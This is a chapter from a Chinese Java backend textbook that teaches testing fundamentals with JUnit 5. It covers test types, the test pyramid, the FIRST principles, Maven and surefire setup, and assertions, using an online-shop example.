MiniMall 的促销规则是：先按活动折扣率打折，**折后金额立即四舍五入到分**，再按折后金额判断满减（满 300 减 30，满 500 减 60）。一位同事觉得每一步都舍入太啰嗦，把舍入挪到了最后，理由是“只舍入一 次，更干净”。他用 100 元、200 元、500 元几个常见金额手工算了算，结果都没变，于是提交上线。 几天后客服接到投诉：用户买了 333.33 元的商品，参加九折活动，结算页显示应付 300.00 元。按原来的规 则，折后 299.997 元先舍入为 300.00 元，满足满 300 减 30，应付 270.00 元；改动之后，299.997 小于 300，满减没有触发，用户多付了 30 元。修改代码只要几秒，代价却是退款、道歉，以及把这段时间的订单 全部重新核对一遍。

48.15 节会真实复现这个场景：只要测试中有一条“折后金额恰好越过门槛”的用例，这次“优化”在提交之 前就会被拦下，报错是 `expected: <270.00> but was: <300.00>` 。

**自动化测试（Automated Test）** 是一段调用被测代码、并用断言自动判断结果是否符合预期的程序。它能

在几秒内重复运行成百上千次，不会疲倦，也不会“这次就不试那个边界了”。

手工测试并不是没用，探索性测试、体验验收都离不开人。问题在于**回归**：每改一次代码，就要把以前验证过 的场景重新验证一遍。功能越多，手工回归越不现实，最后只能凭感觉上线。

### 48.1.2 测试的四个价值

1. **防止回归（Regression）**：回归是指“原来好好的功能，因为新的改动而坏掉”。测试把每一条验证过 的规则固定下来，任何改动只要破坏了它，测试立刻变红。
2. **支撑重构（Refactoring）**：重构是在不改变外部行为的前提下改善代码结构（第 55 章）。“行为没 变”靠什么证明？靠改动前后都能通过的同一组测试。没有测试的重构只是在赌运气。
3. **可执行的文档（Executable Documentation）**：48.16 节的 `OrderStatusTest` 用 36 个用例列出了订

单状态机的每一种组合。文档会过时，而测试一旦和代码不一致就会失败，所以它永远是准确的。新同事 想知道“已支付的订单能不能取消”，读测试就够了。

4. **上线信心（Confidence）**：第 53 章的 CI 流水线会在每次提交时运行全部测试。全部通过，才敢在周五 下午发布；某个测试失败，问题在合并之前就被发现，而不是在用户那里。

**通俗理解** **测试是走钢丝时的安全网**

有安全网的杂技演员敢练更难的动作，因为掉下来也不会受伤；没有安全网，最稳妥的选择就是什么新 动作都不练。写代码也一样：有测试的项目敢改、敢重构，坏了立刻知道；没有测试的项目，大家都不 敢碰那段“能跑就别动”的老代码，它只会越来越烂。

回到准确的说法：测试不能阻止你犯错，它的作用是**让错误在最便宜的时候被发现**——在你的电脑上、 提交之前，而不是在生产环境、用户投诉之后。

### 48.1.3 测试不能做什么

测试只能证明“在这些用例下没有发现错误”，不能证明“程序没有错误”。测试的价值取决于用例选得 好不好，这正是 48.11 节要解决的问题。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

- 测试有成本：写它要花时间，需求变化时还要改它。与实现细节绑得太紧的测试，会让每一次合理的修改 都变成“修测试”的苦差事（第 49 章讨论 Over-mocking）。
- 不是所有代码都值得写测试：一次性的数据脚本、很快会被扔掉的原型、IDE 生成的 getter/setter、没有 逻辑的 DTO，测试的收益都很低。测试应当优先覆盖**业务规则、计算、状态变化、边界和出错处理**。

**开发者思维** **测试不是测试工程师的事吗？**

单元测试必须由写代码的人来写，理由有三个：

1. **只有开发者知道内部结构**：哪个分支处理满减、哪一步做舍入、哪里可能溢出，测试工程师从界面上 看不到。
2. **反馈越快越便宜**：开发者自己运行测试，几秒钟就知道刚才的改动有没有问题；等测试同事几天后发 现，你早已忘了当时为什么这样写。
3. **可测试性是设计质量的体现**：如果一个类很难写测试（构造它要连数据库，判断结果要看控制台）， 通常说明它的职责太多、依赖太紧。写测试的过程会逼你把代码设计得更好，48.16 节注入 `Clock` 就是例子。

测试工程师（QA）关注的是端到端流程、探索性测试和用户视角的质量，与开发者的单元测试互相补 充，而不是互相替代。

### 48.2 测试类型：单元、集成与端到端 MUST KNOW

### 48.2.1 三类测试分别测什么

- **单元测试（Unit Test）**：测试一个类或一小组紧密协作的类，不连接数据库、网络、消息队列，也不依赖 真实时间。MiniMall 中的价格计算、订单状态流转、手机号校验器都适合写单元测试。单个测试通常只 要几毫秒。
- **集成测试（Integration Test）**：测试多个组件能否正确地协作，通常带上真实或接近真实的外部依赖。 例如 MyBatis 的 Mapper 与 MySQL 一起测，SQL 写错了才能暴露；Controller 与参数校验、全局异常 处理一起测，才能确认返回的是 400 和正确的 `ErrorResponse` 。第 49 章会讲 `@MybatisTest` 、 `@WebMvcTest` 与 Testcontainers。
- **端到端测试（End-to-End Test，E2E）**：从用户的视角走完一条完整的业务链路，例如“注册 → 登录 → 下单 → 支付回调 → 查询订单状态”，请求经过 Nginx、应用、MySQL、Redis 和 RabbitMQ，一个 环节都不替换。

### 48.2.2 对比：速度、成本与稳定性

| **维度** | **单元测试** | **集成测试** | **端到端测试** |
| --- | --- | --- | --- |
| 测试对象 | 一个类的逻辑 | 组件协作、SQL、配置 | 完整的用户流程 |
| 运行速度 | 毫秒级 | 秒级 | 秒级到分钟级 |
| 编写与维护成本 | 低 | 中 | 高 |
| 稳定性 | 高（没有外部依赖） | 中（依赖容器与数据） | 低（网络、环境、数据都会波动） |
| 失败时的定位 | 精确到方法 | 定位到组件 | 只知道“流程坏了” |

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

| **维度** | **单元测试** | **集成测试** | **端到端测试** |
| --- | --- | --- | --- |
| 擅长发现 | 逻辑错误、边界错误 | SQL、映射、事务、序列化 | 部署、环境、跨系统问题 |

表中最容易被忽视的是“失败时的定位”。端到端测试失败时，你只知道“下单流程坏了”，接下来要在几十 个类里找原因；单元测试失败时，报错直接告诉你“ `PriceCalculator` 在 333.33 元、九折时算错了”。

### 48.2.3 测试金字塔

**测试金字塔（Test Pyramid）** 描述的是三类测试的合理比例：越往下越多、越快、越便宜，越往上越少、越 慢、越贵。

**端到端测试 E2E** 少量：只覆盖最关键的用户流程，例如下单—支付—查询

**集成测试 Integration** 适量：Mapper + 数据库、Controller + 校验与异常处理

**单元测试 Unit** 大量：业务规则、金额计算、状态流转、校验器、工具类

常被引用的比例是 70% 单元、20% 集成、10% 端到端，但它只是经验值，不是硬性规定。真正的原则是： **每一个错误，都尽量在能发现它的最低层被发现。** 满减门槛算错这种逻辑问题，用单元测试抓，几毫秒； SQL 拼写错误只有连上数据库才能发现，就交给集成测试。

与金字塔相反的形状叫**冰淇淋筒（Ice Cream Cone）**：几乎没有单元测试，主要依靠端到端测试和手工点 检。这样的项目一套测试要跑半小时，还经常因为环境抖动失败，大家逐渐不再相信测试结果，最后测试形同 虚设。

**开发者思维** **金字塔是不是说集成测试不重要？**

不是。有些错误只有集成测试才能发现：MyBatis 的结果映射写错列名、H2 与 MySQL 的方言差异（第

49 章）、事务没有回滚（第 39 章）、JSON 字段名与前端约定不一致。用单元测试去“模拟”这些行 为，测到的只是你对它们的想象。

金字塔说的是**比例和分工**：业务规则放在单元测试里穷尽各种组合；集成测试只验证“各部分接上 了”，不必把 36 种状态组合再测一遍；端到端测试只守住最关键的几条主流程。

### 48.3 好测试的特征：FIRST 原则 MUST KNOW

怎样判断一个测试写得好不好？业界常用 **FIRST** 五个字母来概括：

| **原则** | **含义** | **典型反例** |
| --- | --- | --- |
| **F**ast 快速 | 毫秒级，开发者愿意每次修改后都运行 | 测试中 `Thread.sleep(5000)` ；每个测试都启动完整的Spring 容器 |
| **I**ndependent 独立 | 不依赖其他测试的执行顺序和结果，可以单独运行 | 共享 static 状态；测试 B 使用测试 A 创建的数据（48.6 节调试训练） |
| **R**epeatable 可重复 | 在任何时间、任何机器、任何时区运行结果都相同 | 依赖 `LocalDateTime.now()` 、随机数、外部网络（48.16 节调试训练） |

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

| **原则** | **含义** | **典型反例** |
| --- | --- | --- |
| **S**elf-validating 自我验证 | 用断言自动给出“通过/失败”，不需要人看输出 | 用 `System.out.println` 打印结果，让人眼比对；没有断言的测试（48.13 节） |
| **T**imely 及时 | 与业务代码同时编写，甚至先于业务代码（48.14 节 TDD） | 上线前一天才“补测试”，此时代码已经很难测试 |

本章配套工程的 174 个测试，surefire 统计的执行时间合计约 3 秒，整个 `mvn test` 不到 10 秒。快，开发 者才会频繁运行；独立、可重复，失败才有意义；自我验证，才能交给 CI 自动执行。五条原则是一个整体： 一个时好时坏的测试，比没有测试更糟，因为它会让人习惯性地忽略红色。

**常见错误** **用 main 方法和打印代替测试** **错误写法**：第 13 章的 `MiniMallTimeRules` 用 `main` 方法把结果打印出来，靠人眼与预期比对。作为演 示没有问题，但如果把它当作“测试”：

**Java** `public` `static` `void` `main(String[] args) {`

 `PointsCalculator calculator = new` `PointsCalculator();` `     System.out.println(calculator.pointsFor(new ` `BigDecimal`(` "99.99")));    `` //  `_应该是_`  99 ` }

**后果**：结果对不对全靠人看，没人看时就等于没测；它不能被 Maven 和 CI 自动执行；输出一多，错误 就淹没在屏幕里。

**正确写法**：把“应该是 99”写成断言，让程序自己判断： `assertEquals(99, calculator.pointsFor(new` `BigDecimal("99.99")))` 。断言失败时测试变红，构建失败，不需要任何人盯着屏幕。

### 48.4 JUnit 5 架构与依赖 MUST KNOW

### 48.4.1 从迷你框架到 JUnit 5

第 14 章用几十行代码写过一个迷你测试框架：用注解 `@MyTest` 标记测试方法，运行器通过反射找到这些方 法，为每个测试创建一个新的测试类实例，调用方法，捕获 `AssertionError` 判定失败。**JUnit** 是 Java 世界 事实上的标准测试框架，核心原理与迷你框架完全一样，只是多做了很多工程化的事：自动扫描测试类、生命 周期回调、参数化、扩展模型、与 IDEA 和 Maven 的集成、生成标准的测试报告。

目前的主流版本是 **JUnit 5**。它与 JUnit 4 不兼容：包名从 `org.junit` 变成了 `org.junit.jupiter.api` ，很 多注解也改了名字（ `@Before` → `@BeforeEach` ， `@Ignore` → `@Disabled` ）。网上的旧教程大量使用 JUnit 4，照抄时最容易出问题（48.12 节调试训练）。

### 48.4.2 三个子项目：Platform、Jupiter、Vintage

JUnit 5 不是一个 jar，而是由三个子项目组成： **JUnit Platform（平台）**：运行测试的基础设施。它提供 Launcher API，IDEA、Maven surefire、 Gradle 都通过它来发现和启动测试；它还定义了测试引擎接口 `TestEngine` ，任何测试框架只要实现这个 接口，就能运行在平台上。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

- **JUnit Jupiter**：JUnit 5 的新编程模型（ `@Test` 、 `Assertions` 等，包名 `org.junit.jupiter.api` ），以及 执行这些测试的 Jupiter 引擎。平常说“写 JUnit 5 测试”，指的就是写 Jupiter 测试。
- **JUnit Vintage**：一个兼容引擎，让 JUnit 3、JUnit 4 的老测试也能运行在新平台上。新项目不需要它。

IDEA / Maven surefire / Gradle

启动测试的工具

JUnit Platform Launcher 发现测试、调度引擎、汇总结果

Jupiter 引擎 Vintage 引擎（可选） 其他引擎 junit-jupiter-engine junit-vintage-engine 例如 Cucumber、Spock

JUnit 5 测试 JUnit 4 测试 org.junit.jupiter.api.Test org.junit.Test

这个结构解释了一个常见现象：项目里只有 Jupiter 引擎、类路径上却有某个旧依赖顺带引入的 JUnit 4 jar （所以 `import org.junit.Test;` 能编译通过）时，用 `org.junit.Test` （JUnit 4）标注的测试**根本不会被任** **何引擎认领**，它们被静默地忽略，构建照样成功（48.12 节调试训练）。

### 48.4.3 Spring Boot 项目：spring-boot-starter-test

Spring Boot 项目只需要一个依赖：

`pom.xml`**（节选）** **XML** `<dependency>`

```
  <groupId>org.springframework.boot</groupId>
  <artifactId>spring-boot-starter-test</artifactId>
  <scope>test</scope></dependency>
```

`<scope>test</scope>` 表示它只在编译和运行测试时出现在类路径上，不会被打进最终的 jar（第 18 章）。 它到底带来了什么？用 `mvn dependency:tree` 查看，这里用 `-Dincludes` 只保留与本章有关的部分。 运行结果（节选）：

```
[INFO] com.example:ch48-junit5:jar:1.0.0-SNAPSHOT
[INFO] \- org.springframework.boot:spring-boot-starter-test:jar:3.5.16:test
[INFO]    +- org.assertj:assertj-core:jar:3.27.7:test[INFO]    +- org.hamcrest:hamcrest:jar:3.0:test
[INFO]    +- org.junit.jupiter:junit-jupiter:jar:5.12.2:test
```

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

\[INFO\] \| +- org.junit.jupiter:junit-jupiter-api:jar:5.12.2:test \[INFO\] \| \| \\- org.junit.platform:junit-platform-commons:jar:1.12.2:test

\[INFO\] \| +- org.junit.jupiter:junit-jupiter-params:jar:5.12.2:test \[INFO\] \| \\- org.junit.jupiter:junit-jupiter-engine:jar:5.12.2:test

\[INFO\] \| \\- org.junit.platform:junit-platform-engine:jar:1.12.2:test \[INFO\] +- org.mockito:mockito-core:jar:5.17.0:test

\[INFO\] \\- org.mockito:mockito-junit-jupiter:jar:5.17.0:test

spring-boot-starter-test 自己的 POM 一共声明了 16 个直接依赖，除了上面这些，还有 spring-boot- starter 、 spring-test 、 spring-boot-test 、 spring-boot-test-autoconfigure （第 49 章的测试切片）、 JSON 断言工具 json-path 与 jsonassert 、异步断言工具 awaitility 、 xmlunit-core 等。本章用到的是 两个：**JUnit Jupiter**（运行测试）和 **AssertJ**（流式断言，48.10 节）。**Hamcrest** 是另一种断言风格，

### 48.10 节末尾会简单介绍；Mockito 留到第 49 章。

### 注意版本号：Spring Boot 3.5.16 管理的 Jupiter 是 5.12.2，Platform 是 1.12.2。在 JUnit 5 中，Platform 的主版本号是 1、Jupiter 是 5，次版本号保持一致（1.12 对应 5.12），二者由同一个 BOM 统一发布，不要 被这个差异迷惑。

## 48.4.4 纯 Maven 项目：junit-jupiter 与 surefire

### 不使用 Spring Boot 时，需要自己声明 JUnit 和 surefire 的版本：

**pom.xml（纯 Maven 项目，无 Spring）** **XML**

\<properties\> \<maven.compiler.release\>21\</maven.compiler.release\>

 \<project.build.sourceEncoding\>UTF-8\</project.build.sourceEncoding\> \</properties\>

\<dependencyManagement\> \<dependencies\>

 _\<!-- JUnit BOM：统一管理 Platform、Jupiter、Vintage 各模块的版本 --\>_ \<dependency\>

 \<groupId\>org.junit\</groupId\> \<artifactId\>junit-bom\</artifactId\>

 \<version\>5.12.2\</version\> \<type\>pom\</type\>

 \<scope\>import\</scope\> \</dependency\>

 \</dependencies\> \</dependencyManagement\>

\<dependencies\> _\<!-- 聚合构件：junit-jupiter-api + junit-jupiter-params + junit-jupiter-engine --\>_ \<dependency\>

 \<groupId\>org.junit.jupiter\</groupId\> \<artifactId\>junit-jupiter\</artifactId\>

 \<scope\>test\</scope\> \</dependency\>

\</dependencies\>

\<build\> \<plugins\>

 \<plugin\> \<groupId\>org.apache.maven.plugins\</groupId\>

 \<artifactId\>maven-compiler-plugin\</artifactId\> \<version\>3.14.1\</version\>

 \</plugin\>

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5 _\<!-- 显式写出 surefire 版本：低于 2.22.0 的版本不认识 JUnit Platform --\>_

 \<plugin\> \<groupId\>org.apache.maven.plugins\</groupId\>

 \<artifactId\>maven-surefire-plugin\</artifactId\> \<version\>3.5.6\</version\>

 \</plugin\> \</plugins\>

\</build\>

要点：

- **用 BOM 导入版本**（第 18 章）： junit-jupiter 、 junit-jupiter-params 、 junit-platform-launcher 等模块必须使用相互匹配的版本，交给 junit-bom 统一管理最不容易出错。
- **junit-jupiter 是聚合构件**：它本身没有代码，只是把 API（写测试用）、Params（参数化测试，48.9 节）和 Engine（运行测试用）三个模块一起引进来。只引入 junit-jupiter-api 时，参数化测试会因为 缺少 Params 模块而编译失败；引擎倒是 surefire（本书使用的 3.5.6）发现只有 API 时会自动补上（作 者用 mvn -X test 看到日志 Test dependencies contain org.junit.jupiter:junit-jupiter-api. Resolving org.junit.jupiter:junit-jupiter-engine:5.12.2 ），但这是 surefire 的额外照顾。直接引入 聚合构件，三个模块一个不缺，也不依赖某个插件的特殊行为。
- **显式声明插件版本**：不同版本的 Maven 内置的默认插件版本不同，很老的 surefire 不支持 JUnit Platform。把版本写死，团队和 CI 的行为才一致。

把第 7 章的 Product 和本章 48.5 节的 ProductTest 放进这个工程，执行 mvn test 。运行结果（节选，长 行已折行）：

\[INFO\] --- surefire:3.5.6:test (default-test) @ junit5-plain --- \[INFO\] Using auto detected provider org.apache.maven.surefire.junitplatform.JUnitPlatformProvider \[INFO\] ------------------------------------------------------- \[INFO\] T E S T S

\[INFO\] ------------------------------------------------------- \[INFO\] Running com.example.minimall.entity.ProductTest

\[INFO\] Tests run: 5, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.118 s -- in com.example.minimall.entity.ProductTest

\[INFO\] Results: \[INFO\] Tests run: 5, Failures: 0, Errors: 0, Skipped: 0

\[INFO\] BUILD SUCCESS

Using auto detected provider ... JUnitPlatformProvider 说明 surefire 在测试类路径上发现了 JUnit Platform，于是用 Platform 来运行测试。

**版本说明** **JUnit 6 与 Spring Boot 4**

- JUnit 6.0 于 2025 年 9 月发布。最直观的变化是版本号统一：Platform、Jupiter、Vintage 都使用 6.0.x，不再有“Platform 1.x、Jupiter 5.x”的错位；最低要求 Java 17；Vintage 引擎被标记为弃 用。
- 本书核对时的 Spring Boot 4.0.9 与 4.1.2 管理的 Jupiter 版本都是 6.0.3（Spring Boot 3.5.16 是 5.12.2）。Spring Boot 4 的 Initializr 会按模块生成 spring-boot-starter-webmvc-test 等测试 starter，它们会传递引入 spring-boot-starter-test 。
- 本章写法在 JUnit 6 中不变。作者在配套工程上执行 mvn test -Djunit-jupiter.version=6.0.3 ， 174 个测试全部通过，依赖树中的 Platform 也变成了 6.0.3。一个可见的差别是：5.12 会静默忽略

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

写错签名的 `@Test` 方法，JUnit 6 则在发现阶段给出警告（48.12 节调试训练）。按 JUnit 官方发布 说明，这类发现阶段的检查从 5.13 开始引入，JUnit 6 沿用了它。

**深入原理** **surefire 是怎样找到并运行你的测试的？**

1. **按类名挑选测试类**：surefire 扫描 `target/test-classes` ，默认只挑选类名匹配 `Test*` 、 `*Test` 、 `*Tests` 、 `*TestCase` 的类，并默认排除内部类（ `**/*$*` ）。 `@Nested` 内部类不会被单独挑选，而是 由外部类“带出来”。
2. **选择 Provider**：发现测试类路径上有 JUnit Platform 的构件（只引入 Jupiter API 也会把它带进 来），就使用 `JUnitPlatformProvider` 。
3. **启动独立的测试 JVM**：默认 `forkCount=1` 、 `reuseForks=true` ，所有测试类在同一个子 JVM 中运 行，这一点对 48.6 节的“共享 static 状态”很关键。
4. **加载测试引擎**：Platform 通过 Java 的 `ServiceLoader` 机制寻找引擎。作者解压 `junit-jupiter-` `engine-5.12.2.jar` ，其中的 `META-INF/services/org.junit.platform.engine.TestEngine` 文件只有 一行： `org.junit.jupiter.engine.JupiterTestEngine` 。类路径上没有哪个 jar 声明 Vintage 引擎， JUnit 4 的测试就没人管。
5. **构建测试树并执行**：Jupiter 引擎用反射找出带 `@Test` 的方法（不能是 `private` 、 `static` ，返回值 必须是 `void` ），构建“类 → 嵌套类 → 方法 → 参数化调用”的树，逐个创建实例、执行生命周期 方法与测试方法，把结果通过监听器报告给 surefire，surefire 再写出控制台日志和 `target/surefire-reports` 中的报告。

第 14 章的迷你运行器做的正是第 5 步的简化版。

### 48.5 第一个测试与断言 MUST KNOW

### 48.5.1 测试放在哪里、叫什么名字

按照 Maven 的目录约定（第 18 章），被测代码和测试代码分开存放，但包名保持一致：

| **内容** | **路径** |
| --- | --- |
| 被测类 | `src/main/java/com/example/minimall/entity/Product.java` |
| 测试类 | `src/test/java/com/example/minimall/entity/ProductTest.java` |

- **同一个包**：测试可以访问包级私有（不写修饰符）的成员，目录结构也一一对应。IDEA 中按 `Ctrl+Shift+T` 可以在类和它的测试之间来回跳转，没有测试时还能直接生成。
- **类名为“被测类名 + Test”**：这不只是习惯，surefire 默认只运行名字匹配 `*Test` 等模式的类（48.4 节）。
- **不需要** `public` ：JUnit 5 的测试类和测试方法用包级访问权限即可，JUnit 官方文档也推荐省略 `public` ，减少噪音。但它们不能是 `private` 。

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

## 48.5.2 第一个测试：ProductTest

被测类是第 7 章 Product 的精简版（配套源码 entity/Product.java ）：构造器校验名称、价格和库存； decreaseStock 在数量不大于 0 时抛出 IllegalArgumentException ，库存不足时抛出 IllegalStateException ； changePrice 拒绝负数价格。第 14 章你用迷你框架测试过它，现在换成 JUnit 5：

**src/test/java/com/example/minimall/entity/ProductTest.java** **Java**

package com.example.minimall.entity;

import org.junit.jupiter.api.BeforeEach; import org.junit.jupiter.api.Test;

import java.math.BigDecimal;

import static org.junit.jupiter.api.Assertions.assertAll; import static org.junit.jupiter.api.Assertions.assertEquals; import static org.junit.jupiter.api.Assertions.assertThrows;

class ProductTest {

 private Product keyboard;

 @BeforeEach void setUp() {

 keyboard = new Product("机械键盘", new BigDecimal("299.00"), 10); }

 @Test void should\_reduceStock\_when\_decreaseStock() {

 keyboard.decreaseStock(3);

 assertEquals(7, keyboard.getStock()); }

 @Test void should\_throw\_when\_stockNotEnough() {

 IllegalStateException e = assertThrows(IllegalStateException.class, () -\> keyboard.decreaseStock(11));

 assertEquals("库存不足：机械键盘 剩余 10，需要 11", e.getMessage()); assertEquals(10, keyboard.getStock(), "扣减失败时库存不能改变"); }

 @Test void should\_keepAllFields\_when\_created() {

 Product mouse = new Product("鼠标", new BigDecimal("59.90"), 5);

 assertAll("新商品的字段", () -\> assertEquals("鼠标", mouse.getName()), () -\> assertEquals(new BigDecimal("59.90"), mouse.getPrice()), () -\> assertEquals(5, mouse.getStock())); }

 _// 另外两个测试：扣减数量为 0、改价为负数，写法相同，见配套源码_ }

### 逐项解释：

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

- **@Test** 来自 org.junit.jupiter.api 包，标记“这是一个测试方法”。一定要确认 import 的是这个包， 而不是 JUnit 4 的 org.junit.Test （48.12 节调试训练）。
- **@BeforeEach** 标记的方法在**每个**测试方法之前执行一次，所以每个测试拿到的都是库存为 10 的新键盘，

### 互不影响。48.6 节详细讨论生命周期。

- **静态导入断言**： Assertions 类中全是静态方法， import static 之后可以直接写 assertEquals(...) ， 读起来像语言的一部分（第 7 章）。
- **assertEquals(expected, actual)** ：第一个参数是期望值，第二个是实际值，顺序不能写反。可选的最后 一个参数是失败时显示的说明，例如“扣减失败时库存不能改变”。
- **判定规则**：测试方法正常结束就是**通过**；抛出断言错误（ AssertionFailedError ，它是 AssertionError 的子类）就是**失败（Failure）**；抛出其他异常就是**错误（Error）**，通常说明测试代码或被测代码本身出 了意外。

### 在 IDEA 中点击类名左侧的绿色箭头即可运行；命令行执行 mvn test -Dtest=ProductTest 。运行结果（节 选，长行已折行）：

\[INFO\] Running com.example.minimall.entity.ProductTest \[INFO\] Tests run: 5, Failures: 0, Errors: 0, Skipped: 0, Time elapsed: 0.027 s

 -- in com.example.minimall.entity.ProductTest

### 48.5.3 常用断言一览

| **断言** | **作用** | **说明** |
| --- | --- | --- |
| assertEquals /assertNotEquals | 相等 / 不相等 | 用 equals 比较； double 要传第三个参数作为误差范围 |
| assertTrue / assertFalse | 条件成立 / 不成立 | 例如 assertTrue(status.isCancellable()) |
| assertNull / assertNotNull | 是否为 null | 例如生成的订单号不能为 null |
| assertSame / assertNotSame | 是否同一个对象（ == ） | 例如缓存必须返回同一个实例 |
| assertThrows /assertThrowsExactly | 必须抛出指定类型的异常，并返回该异常 | 前者接受子类，后者要求类型完全相同 |
| assertDoesNotThrow | 不能抛出任何异常 | 返回被执行代码的结果 |
| assertAll | 执行全部断言，一次报告所有失败 | 48.5.6 节 |
| assertTimeout | 必须在限定时间内完成 | 48.5.7 节 |
| fail | 直接判定失败 | 用于“不应该执行到这里”的分支 |

### 48.5.4 读懂失败信息

### 测试失败时，报告里的信息越清楚，排查越快。作者把几种故意写错的断言放在一个演示类 AssertionFailureDemoTest 中运行（例如扣减了 2 件，却断言库存是 7）：

**Java**

assertEquals(7, keyboard.getStock()); _// f1_ assertEquals(7, keyboard.getStock(), "扣减 3 件后库存应为 7"); _// f2_

assertTrue(keyboard.getStock() \> 10, () -\> "库存应大于 10，实际为 " + keyboard.getStock()); _// f8_

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

### 运行结果（surefire 末尾的失败汇总，节选）：

\[ERROR\] AssertionFailureDemoTest.f1\_assertEquals:22 expected: \<7\> but was: \<8\> \[ERROR\] AssertionFailureDemoTest.f2\_assertEqualsWithMessage:28 扣减 3 件后库存应为 7 ==\> expected: \<7\> but was: \<8\>

\[ERROR\] AssertionFailureDemoTest.f8\_assertTrue:62 库存应大于 10，实际为 10 ==\> expected: \<true\> but was: \<false\>

- 类名.方法名:行号 直接指出失败的位置，双击 IDEA 中的报错即可跳到那一行。
- expected: \<7\> but was: \<8\> 是 JUnit 的标准格式，尖括号用来暴露首尾空格等看不见的差异。
- 自定义说明出现在 ==\> 之前。 assertTrue 失败时只会说 expected: \<true\> but was: \<false\> ，几乎没

### 有信息量，所以布尔断言最好带上说明。

- f8 的说明用了 Lambda（ Supplier\<String\> ），字符串只在断言失败时才拼接，适合说明文字计算成本 较高的场合。

### 常见错误 期望值和实际值写反

### 错误写法： assertEquals(actual, 7) ，其中 actual 是实际计算出的 8。

### 后果：测试照样会失败，但报告说的是反话。作者实测输出为 expected: \<8\> but was: \<7\> ：看报告的 人会以为“程序算出了 7，而正确答案是 8”，沿着错误的方向排查。

### 正确写法：JUnit 的参数顺序永远是 assertEquals(期望值, 实际值) 。如果总记不住，可以改用 48.10

### 节的 AssertJ： assertThat(实际值).isEqualTo(期望值) ，语序就是自然语言的语序。

## 48.5.5 测试异常：assertThrows 并检查消息

### 异常路径和正常路径同样重要：库存不足时必须抛出 IllegalStateException ，而且不能扣成负数。回看 should\_throw\_when\_stockNotEnough ，它做了三件事：

1. assertThrows(IllegalStateException.class, () -\> keyboard.decreaseStock(11)) ：第二个参数是一个 Lambda（ Executable ），JUnit 执行它，并检查是否抛出了指定类型的异常。
2. assertThrows **返回捕获到的异常**，接着断言它的消息。只检查类型是不够的：同一个方法可能在不同情 况下抛出同类型的异常，只有检查消息（或第 11 章的错误码）才能确认是“库存不足”这条规则在起作 用。
3. 断言库存仍然是 10：**失败的操作不能留下副作用**，这往往比异常本身更重要。

### 三种典型的失败（同样来自演示类），运行结果：

\[ERROR\] AssertionFailureDemoTest.f3\_assertThrowsNothing:33 Expected java.lang.IllegalStateException to be thrown, but nothing was thrown.

\[ERROR\] AssertionFailureDemoTest.f4\_assertThrowsWrongType:38 Unexpected exception type thrown, expected: \<java.lang.IllegalStateException\>

 but was: \<java.lang.IllegalArgumentException\> \[ERROR\] AssertionFailureDemoTest.f12\_messageMismatch:85 expected: \<库存不足\>

 but was: \<库存不足：机械键盘 剩余 10，需要 11\>

### f3 扣减了 10 件（恰好等于库存，不该抛异常）；f4 扣减了 -1 件，抛出的是 IllegalArgumentException ，

### 详细报告中还附带了 Caused by: java.lang.IllegalArgumentException: 扣减数量必须大于 0：-1 ，真实的

Java 后端开发完整自学教材 · 第四卷 第 48 章 测试基础与 JUnit 5

异常一目了然；f12 只写了消息的前半段。需要只比较一部分消息时，可以用 `assertTrue(e.getMessage().startsWith(...))` ，或者 48.10 节 AssertJ 的 `hasMessageContaining` 。

**常见错误** **用 try/catch 测试异常，却忘了 fail** **错误写法**：

**Java**

```
try {
    keyboard.decreaseStock(11);
```

} `catch (IllegalStateException e) {` `     assertEquals( `"库存不足：机械键盘 剩余`  10 `，需要`  11", e.getMessage()); `

```
}
```

**后果**：如果 `decreaseStock` 的校验被人删掉了，方法不再抛异常，catch 块不会执行，测试却**照样通过** ——它什么也没有保护。这是 JUnit 4 时代非常常见的写法。

**正确写法**：用 `assertThrows` ，没有抛出异常时它会明确失败（就是上面 f3 的报错）。如果确实需要 try/catch，一定要在被测调用的下一行写上 `fail("`应该抛出`  IllegalStateException") ` 。

### 48.5.6 assertAll：一次看到全部失败

普通断言遇到第一个失败就抛出异常，后面的断言不再执行。检查一个对象的多个属性时，你可能修好第一 个，运行一次，才发现第二个也错了。 `assertAll` 会执行全部断言，再把所有失败一起报告。演示类中故意 把名称和库存都写错，运行结果：

` [ERROR]   AssertionFailureDemoTest.f5_assertAll:44  `新商品的字段`  (2 failures) ` `org.opentest4j.AssertionFailedError: expected: <`无线鼠标`> but was: <`鼠标\>

```
org.opentest4j.AssertionFailedError: expected: <6> but was: <5>
```

异常类型是 `MultipleFailuresError` ，标题就是 `assertAll` 的第一个参数。它适合验证**同一个结果的多个方** **面**（新建商品的各个字段、响应 DTO 的各个属性）；如果是不同的行为，应该拆成不同的测试方法。

### 48.5.7 assertTimeout 与 assertTimeoutPreemptively

`assertTimeout(Duration.ofMillis(100), () -> ...)` 要求代码在 100 毫秒内完成。演示类中让代码睡眠 300 毫秒，两个方法的运行结果：

```
[ERROR]   AssertionFailureDemoTest.f6_assertTimeout:52          execution exceeded timeout of 100 ms by 204 ms
[ERROR]   AssertionFailureDemoTest.f7_assertTimeoutPreemptively:57 execution timed out after 100 ms
```

两者的区别在于“超时之后还等不等”：

- `assertTimeout` 在**当前线程**中执行代码，等它执行完，再报告“超出了 204 毫秒”。
- `assertTimeoutPreemptively` 在**另一个线程**中执行（报告中的 `junit-timeout-thread-1` ），一到 100 毫 秒就中止。它不会被死循环卡住，但代码换了线程执行，依赖 `ThreadLocal` 的逻辑（例如第 39 章 Spring 事务绑定在当前线程上）会出现意想不到的问题。

一般优先使用 `assertTimeout` 。还要记住：超时断言只是防止“明显变慢”的安全网，测试机器的速度时快 时慢，它不能代替正式的性能测试（第 59 章）。48.8.4 节会给大购物车的计算加上 1 秒的超时断言。

| Java 后端开发完整自学教材 · 第四卷 | 第 48 章 测试基础与 JUnit 5 |
| --- | --- |
